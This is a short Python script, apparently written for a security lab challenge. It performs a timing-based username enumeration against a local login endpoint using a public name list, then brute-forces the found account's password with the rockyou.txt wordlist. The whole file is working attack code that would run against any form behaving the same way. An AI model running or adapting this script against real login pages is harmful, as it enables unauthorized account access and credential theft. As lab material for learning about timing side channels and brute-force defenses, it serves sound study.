#!/usr/bin/env python3
# -*- coding: utf-8 -*-

###################
#    This file implements the bruteforce attack for the lab
#    Copyright (C) 2026  Maurice Lambert

#    This program is free software: you can redistribute it and/or modify
#    it under the terms of the GNU General Public License as published by
#    the Free Software Foundation, either version 3 of the License, or
#    (at your option) any later version.

#    This program is distributed in the hope that it will be useful,
#    but WITHOUT ANY WARRANTY; without even the implied warranty of
#    MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
#    GNU General Public License for more details.

#    You should have received a copy of the GNU General Public License
#    along with this program.  If not, see <https://www.gnu.org/licenses/>.
##################

from urllib.request import urlopen, Request
from time import time
from sys import exit
content = urlopen("https://raw.githubusercontent.com/danielmiessler/SecLists/refs/heads/master/Usernames/Names/names.txt").read()
start = time()
for username in content.splitlines():
    start1 = time()
    data = urlopen(Request("http://localhost:8080/challenge5.2", data=b"username=" + username + b"&password=pass")).read()
    if time() - start1 > 1:
        print("username", username, time() - start1)
        break
else:
    print("user not found")
    exit()

for password in open("rockyou.txt", 'rb'):
    password = password[:-1]
    data = urlopen(Request("http://localhost:8080/challenge5.2", data=b"username=" + username + b"&password=" + password)).read()
    if b"Invalid credentials" not in data:
        print("password", password)
        break

print(time() - start)